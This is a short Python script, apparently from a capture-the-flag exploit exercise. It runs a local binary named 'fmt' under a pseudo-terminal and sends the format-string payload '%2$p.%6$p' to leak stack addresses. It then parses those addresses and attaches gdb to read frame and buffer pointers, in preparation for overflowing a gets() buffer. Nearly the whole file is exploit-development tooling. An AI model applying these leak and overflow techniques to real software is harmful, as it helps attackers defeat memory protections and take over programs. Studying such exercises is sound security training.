#!/usr/bin/env python3
import os, pty, subprocess, re, time, select, sys

def rd(fd,t=0.5):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.05)
        if r:
            try: d=os.read(fd,4096)
            except OSError: break
            if not d: break
            out+=d
    return out

m,s=pty.openpty()
p=subprocess.Popen(['./fmt'],stdin=s,stdout=s,stderr=s,close_fds=True)
os.close(s)
o=rd(m,0.4)
os.write(m,b'%2$p.%6$p\n')
o+=rd(m,0.6)
print('OUT', o)
nums=re.findall(rb'0x[0-9a-fA-F]+',o)
leak2=int(nums[0],16); leak6=int(nums[1],16)
print('leak2=%#x leak6=%#x delta=%#x'%(leak2,leak6,leak6-0x5c))
print('pid',p.pid)
# now process is blocked in gets. attach gdb
g=subprocess.run(['gdb','-q','-batch','-p',str(p.pid),
   '-ex','printf "EBP=%p BUF=%p ESP=%p\\n", $ebp, $ebp-0x6c, $esp',
   '-ex','detach'],capture_output=True,text=True)
print(g.stdout)
print(g.stderr)
try:p.kill()
except:pass
os.close(m)
